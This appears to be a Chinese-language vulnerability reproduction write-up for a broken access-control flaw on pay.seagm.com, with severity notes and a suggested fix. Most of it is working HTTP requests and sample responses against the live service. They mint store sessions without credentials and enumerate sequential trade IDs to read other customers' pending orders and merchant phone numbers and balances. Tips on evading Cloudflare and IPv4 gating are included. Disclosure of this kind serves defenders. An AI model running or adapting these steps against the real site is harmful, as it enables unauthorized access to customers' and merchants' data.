# pay.seagm.com /select?trade_id= —— 店铺级授权代替订单归属校验（同店横向越权读单）

## 一句话
`/select` 的鉴权条件是「trade 所属店铺 == 会话所属店铺」，**不是**「trade 属于调用者」。
店铺会话可由任何人零凭据自铸，于是同店任一顾客会话可读该店其他账号的待付订单。

## 与相邻条目的区别（别当重复）
- `seagm-mini-store-order-detail-missing-ownership-trade-uuid`：mini.seagm.com `/api/store/order-detail`，
  靠**随机 trade uuid**（不可枚举）开路，完全无 token 也可读。
- 本条：pay.seagm.com 的**收银台页面** `/select`，靠**连续数字 trade_id** 开路，
  但需要一份**同店**的 `seagm_store_id` 会话。两条是不同主机、不同端点、不同门槛，可互补。

## 原理
1. `seagm_store_id` 是店铺维度的 cookie（`Domain=.seagm.com`），由
   `GET https://pay.seagm.com/mini/redirect?payment-token=...` 下发，代表「某 mini 店铺的结算会话」，
   而不是「某个买家 / 某张订单」。
2. `/select?trade_id=N&mch_code=seagm` 取单时只把 trade 的 store_id 与 cookie 里的 store_id 比对。
3. 店铺会话可以零凭据造：`POST https://mini.seagm.com/api/store/current-user` 用前端 bundle
   （`app.<hash>.js`）里硬编码的 RSA 公钥加密 `"<ssoid>|<unix_ts>"`（PKCS#1 v1.5）即得
   `{"user":{"id":...,"token":"...","is_auth_login":1}}`；guest 店连加密都不用，`{"token":"x"}` 直接给 guest token。
4. trade_id 是连续递增数字 → 同店范围内可遍历。

## 前置
- 目标店铺的 `M-Store` 值（公开店铺标识即可）。
- 该店铺处于 Pending Pay 状态的订单（任意人下单即产生）。
- 通道：pay.mini 前置 Cloudflare；平台代理可能对该主机 TLS EOF，建议 `--noproxy '*'` / `requests trust_env=False`；
  mini.seagm.com 若遇 `154B Service error` 说明 IPv4 源被门控，换 IPv6 源。

## 复现步骤

### 0) 自铸店铺身份（无需任何真实凭据）
```http
POST https://mini.seagm.com/api/store/current-user
Origin: https://mini.seagm.com
App-Version: 2.1.8
M-Store: <STORE>
Content-Type: application/json

{"code":"<base64(RSA_PKCS1v15(pubkey, '<ssoid>|<unix_ts>'))>"}
```
→ `HTTP 200 {"errcode":200,"data":{"user":{"id":<uid>,"token":"<STORE_TOKEN>","is_auth_login":1}}}`

### 1) 建一张本店订单，拿 pay 跳转凭据
```http
POST https://mini.seagm.com/api/store/create-order
Origin: https://mini.seagm.com
App-Version: 2.1.8
M-Store: <STORE>
Authorization: <STORE_TOKEN>
Content-Type: application/json

{"mode":"directtopup","type_id":<tid>,"quantity":1,"pay_method_id":<pmid>,
 "pay_method_name":"<任意渠道>","browser":1,"category_id":<cid>,
 "email":"<自建邮箱>","total_fee_amount":0,"paymentRestricted":0,
 "supplier":"seagm_pay","needLogin":"N",
 "account_info":{"playerid":"<PLAYER_ID>"}}
```
→ `{"errcode":200,"data":{"trade_id":<N>,"redirect":"https://pay.seagm.com/mini/redirect?payment-token=<token>"}}`

### 2) 换出店铺结算会话 cookie
```
GET https://pay.seagm.com/mini/redirect?payment-token=<token>     # 不跟随跳转
→ 302 Location: <第三方网关>
   Set-Cookie: seagm_store_id=<STORE_SESSION>; domain=.seagm.com
```
这枚 cookie 是**店铺**会话：本店所有单共用同一 store_id 命名空间。

### 3) 核心：用本会话读同店他人订单
```
GET https://pay.seagm.com/select?trade_id=<他人单号>&mch_code=seagm
Cookie: seagm_store_id=<STORE_SESSION>
```
→ `HTTP 200 ~170KB`，页面内嵌：
```
clientData = {"origin_sess_id":"<本会话>",
              "user":{"id":<店铺商户账号 id>,"name":"<商户账号名>"},
              "tradePayAmount":"35.65","currencyTrade":"THB",
              "trade_id":<他人单号>,
              "payUrl":"https://pay.seagm.com/create?mch_code=seagm&trade_id=<他人单号>",
              "auto_use_balance":82.55,"has_payment_password":true}
正文: SEAGM Balance (THB): <b>THB 802.43</b>
```
注意泄露的两层：
- **订单层**：他人单号的应付额、币种（横向）
- **商户层**：该店铺商户账户的 id / 名称 / **手机号** / SEAGM 余额 / 限额（同一页面顺带吐）

## 判据（必须三态对照）
| 请求 | 预期 | 含义 |
|---|---|---|
| 同店他人 trade + 本会话 | 200，页面含 trade 特定金额（~170KB） | 越权成立 |
| 他店 trade + 本会话 | 200，"No authorization to access this trade."（~17.9KB） | 跨店隔离成立 |
| 任意 trade + 无 cookie | 200，同文案（~17.6KB） | 排除公开可读误报 |

分叉靠**响应体积 + 页面是否含 trade 特定字段**，不要只看状态码（三态都是 200）。

反向验证：用 B 会话读 A 的单，同样应 200 渲染 —— 证明不是「会话恰好=订单 owner」。

## 失败时的常见原因
1. trade 不是 Pending Pay 状态（已付/已作废的单可能不渲染）。
2. `M-Store` / 会话与目标单**不同店** → 必然 noauth，这是设计内的隔离，不是误报。
3. 走了平台代理 / IPv4 源被门控 → `154B Service error`、TLS EOF、或拿到边缘页造成假阴性。
4. trade_id 用错量级（跨店铺 trade_id 全局递增，同店号段可能稀疏；需要先有一张真实同店单确认号段）。
5. 频控：串行 ≥3s，避免 CF 拦截。

## 影响与定级
- 泄漏：**同店**其他顾客待付单的 trade_id / 应付额 / 币种；该店**商户账户**的名称、id、手机号、SEAGM 余额、限额。
- 不泄漏买家 PII、商品明细、支付凭据。
- 门槛：trade_id 连续可枚举（比 uuid 低）+ 店铺会话零成本自铸 → 但作用域被限制在同一店铺内，故定 low。
- 若目标店铺本身是敏感商户（大额余额），同类缺口应上调到 medium/high 再评。

## 修复方向
`/select` 应以「调用者身份 == trade 归属用户」为授权条件，或在服务端把 trade 与下单会话绑定
（一次性 payment-token 兑换后即失效），而不是仅比对 store_id。